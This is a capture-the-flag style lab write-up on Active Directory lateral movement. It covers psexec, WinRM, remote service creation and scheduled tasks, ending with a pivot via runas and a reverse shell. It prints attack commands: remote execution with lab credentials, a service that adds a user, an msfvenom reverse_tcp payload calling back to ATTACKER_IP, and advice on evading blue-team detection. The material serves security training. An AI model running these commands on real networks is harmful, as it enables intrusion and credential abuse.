## Network Diagram 

<img width="1200" height="626" alt="image" src="https://github.com/user-attachments/assets/e2c68c47-b46d-4243-afac-1bcb31b1d602" />

## Task 1 - Introduction

In this room, we will look at lateral movement, a group of techniques used by attackers to move around the network while creating as few alerts as possible.

We can get the credentials simulating that we have breached the AD - http://distributer.za.tryhackme.com/creds . It provides access to SSH & RDP.

<img width="773" height="186" alt="image" src="https://github.com/user-attachments/assets/7850849f-b133-46dc-9368-35f98091b5c0" />


## Task 2 - Moving through the Network

Lateral movement = techniques to move across a network after initial access, to reach goals, bypass restrictions, add footholds, and evade detection

<img width="609" height="251" alt="image" src="https://github.com/user-attachments/assets/fb5b9137-2d0a-4820-8bc6-efef0f27c367" />

Lateral movement might need to be used to circumvent firewall restrictions, it is also helpful in evading detection. In our example, even if the Marketing workstation had direct access to the code repository, it is probably desirable to connect through the developer's PC. This behaviour would be less suspicious from the standpoint of a blue team analyst checking login audit logs.

### Attacker's perspective -

- There are several ways in which an attacker can move laterally. The simplest way would be to use standard administrative protocols like `WinRM, RDP, VNC or SSH` to connect to other machines around the network.
- While a user from IT connecting to the web server via RDP might be usual and go under the radar, care must be taken not to attempt suspicious connections (e.g. why is the local admin user connecting to the DEV-001-PC from the Marketing-PC?).

### Administrators and UAC -

While performing most of the lateral movement techniques introduced throughout the room, we will mainly use administrator credentials. While one might expect that every single administrator account would serve the same purpose, a distinction has to be made between two types of administrators:

1. **Local accounts part of the local Administrators group**
2. **Domain accounts part of the local Administrators group**

**UAC remote restriction filters the token of any local admin account connecting remotely (RPC/SMB/WinRM)**, blocking privileged actions — except the built-in default Administrator (RID 500), which always gets a full token remotely, and except RDP, which always gives a full token to any local admin since it's interactive.

| | Local Administrator(s) | Default Administrator |
|---|---|---|
| What it is | Any local account you (or someone) added to the local Administrators group | The built-in account created automatically when Windows is installed (SID ends in `-500`) |
| Remote admin actions (SMB/RPC/WinRM) | Blocked — gets filtered token | Allowed — gets full token, UAC remote restriction doesn't apply to it |
| Why | Subject to `LocalAccountTokenFilterPolicy` | Explicitly exempted from that policy by Windows |

## Task 3 - Spawning Process Remotely 

This task will look at the available methods an attacker has to spawn a process remotely, allowing them to run commands on machines where they have valid credentials.

### Psexec -

- **Ports: 445/TCP (SMB)**
- **Required Group Memberships: Administrators**

#### The way psexec works is as follows -

1. Connect to Admin$ share and upload a service binary. Psexec uses psexesvc.exe as the name.
2. Connect to the service control manager to create and run a service named PSEXESVC and associate the service binary with C:\Windows\psexesvc.exe.
3. Create some named pipes to handle stdin/stdout/stderr.


<img width="719" height="429" alt="image" src="https://github.com/user-attachments/assets/9990600e-9803-4e2d-a094-649441606d73" />

To run psexec, we only need to supply the required administrator credentials for the remote host and the command we want to run.

```powershell
psexec64.exe \\MACHINE_IP -u Administrator -p Mypass123 -i cmd.exe
```

### Remote Process Creation Using WinRM -

1. **Ports: 5985/TCP (WinRM HTTP) or 5986/TCP (WinRM HTTPS)**
2. **Required Group Memberships: Remote Management Users**

#### From CMD -
To connect to a remote Powershell session from the _command line_, we can use the following command:

```powershell
winrs.exe -u:Administrator -p:Mypass123 -r:target cmd
```

#### From Powershell -

We can achieve the same from Powershell, but to pass different credentials, we will need to create a PSCredential object:

```powershell
$username = 'Administrator';
$password = 'Mypass123';
$securePassword = ConvertTo-SecureString $password -AsPlainText -Force; 
$credential = New-Object System.Management.Automation.PSCredential $username, $securePassword;
```

Once we have our PSCredential object, we can create an interactive session using the Enter-PSSession cmdlet:

```powershell
Enter-PSSession -Computername TARGET -Credential $credential
```

Powershell also includes the Invoke-Command cmdlet, which runs ScriptBlocks remotely via WinRM. Credentials must be passed through a PSCredential object as well:

```powershell
Invoke-Command -Computername TARGET -Credential $credential -ScriptBlock {whoami}
```

### Remotely Creating Services Using sc -

- Ports:
1. 135/TCP, 49152-65535/TCP (DCE/RPC)
2.  445/TCP (RPC over SMB Named Pipes)
3.  139/TCP (RPC over SMB Named Pipes)

- **Required Group Memberships: Administrators**

`sc.exe` creates a service on a remote host by connecting to the Service Control Manager (SVCCTL) via RPC in several ways :

1. DCE/RPC path (primary attempt):
- Your client first hits port 135 — this is the Endpoint Mapper (EPM), basically a "directory service" that says "which port is SVCCTL listening on right now?"
- EPM replies with a dynamic port (somewhere in 49152–65535) where SVCCTL actually lives
- Your client then connects to that port to actually talk to SVCCTL and create the service.

<img width="995" height="426" alt="image" src="https://github.com/user-attachments/assets/a7843b53-4e5d-487d-80ee-88f3a2502644" />

2. SMB named pipes path (fallback):
- If the RPC/dynamic-port route fails (e.g., blocked by firewall), sc falls back to reaching SVCCTL via SMB — over port 445 (or 139 for older NetBIOS) — using a named pipe instead of a raw RPC port.

<img width="983" height="209" alt="image" src="https://github.com/user-attachments/assets/a26daa1e-3936-4f6f-8c88-902499001b65" />

 > If ports 135, 139, 445 are closed, we won't be able to create a service on a Windows system !

```powershell
#Creating a svc
sc.exe \\TARGET create THMservice binPath= "net user munra Pass123 /add" start= auto

# Starting a svc
sc.exe \\TARGET start THMservice

# Stop a svc
sc.exe \\TARGET stop THMservice

# Delete a svc
sc.exe \\TARGET delete THMservice
```

### Creating Scheduled Tasks Remotely -

```powershell
# Create a sch task
schtasks /s TARGET /RU "SYSTEM" /create /tn "THMtask1" /tr "<command/payload to execute>" /sc ONCE /sd 01/01/1970 /st 00:00 

# Run a sch task
schtasks /s TARGET /run /TN "THMtask1" 

# Delete a sch task
schtasks /S TARGET /TN "THMtask1" /DELETE /F
```

> A regular reverse shell .exe doesn't send the "I'm a valid service" signal SCM expects, so SCM kills the process shortly after start — killing your shell with it. msfvenom -f exe-service wraps the payload in a proper service executable that satisfies SCM's handshake, so the process (and your shell) stays alive.

```bash
msfvenom -p windows/shell/reverse_tcp -f exe-service LHOST=ATTACKER_IP LPORT=4444 -o myservice.exe
```

#### Pivot from JMP host (as tony.holland) -> t1_leonard.summers user -

THMJMP2 credentials - `tony.holland:Mhvn2334`

Assuming we already have a compromised administrative access, we have the following credentials-  `t1_leonard.summers:EZpass4ever` account.

- First SSH into tony's account :
- 
<img width="836" height="138" alt="image" src="https://github.com/user-attachments/assets/1bcb0b15-e7d5-4565-8ccd-29f80f919827" />

- Using `t1_leonard.summers` credentials to upload our payload to the _ADMIN$_ share of THMIIS using smbclient.

<img width="869" height="66" alt="image" src="https://github.com/user-attachments/assets/043ccd88-3a6d-4e42-8125-5a908be1ae93" />


- Currently we are user tony.holland & we need to run the uploaded executable to get shell of `t1_leonard.summers`

The check here is :
- sc.exe can't take credentials directly, so to run it as t1_leonard.summers, you need a shell authenticated as that user.
-  Plain `runas /netonly /user:... cmd.exe` spawns the new cmd on an invisible session (useless over SSH, no GUI to see/type into it)

So instead, use `runas` to launch a reverse shell payload as the command, which connects back out to you, giving you an actual usable shell running with `t1_leonard.summers's` network credentials.

<img width="1055" height="124" alt="image" src="https://github.com/user-attachments/assets/7cc69279-c428-4774-8110-2330a741108e" />

> `/netonly` means the credentials (t1_leonard.summers) are used only when this process reaches out over the network to authenticate to something else (like SMB, RPC, or sc.exe talking to another machine).
> Locally, on THMJMP2 itself, Windows does not switch our identity — the process still runs under our original logged-in token (tony.holland). So if we run whoami inside that shell, it'll still say tony.holland

<img width="601" height="350" alt="image" src="https://github.com/user-attachments/assets/d64b9558-6d5b-4594-bf70-156dff2037a4" />



Now create a service that runs our executable created with msfconsole

<img width="927" height="74" alt="image" src="https://github.com/user-attachments/assets/90506112-2c47-4ccb-837a-e3fe7aebabb8" />

Setting up a listener on our attacker machine using msfconsole to catch the shell once sc runs our msf created executable.

<img width="1136" height="134" alt="image" src="https://github.com/user-attachments/assets/b86aa7b0-f775-4364-8c0e-a9606a26fabb" />

Run the service which we have created :
<img width="658" height="226" alt="image" src="https://github.com/user-attachments/assets/721520eb-d55b-450e-ae69-f2d3fd2f7562" />

Catch the shell in msfconsole listener
<img width="1115" height="913" alt="image" src="https://github.com/user-attachments/assets/3e0e78eb-bdf5-4d9a-b0d8-13b2a56dcf9f" />

> 1. After running the "flag.exe" file on t1_leonard.summers desktop on THMIIS, what is the flag? 
<img width="432" height="204" alt="image" src="https://github.com/user-attachments/assets/b65c3c01-79c3-45ab-a353-49bc342f894e" />
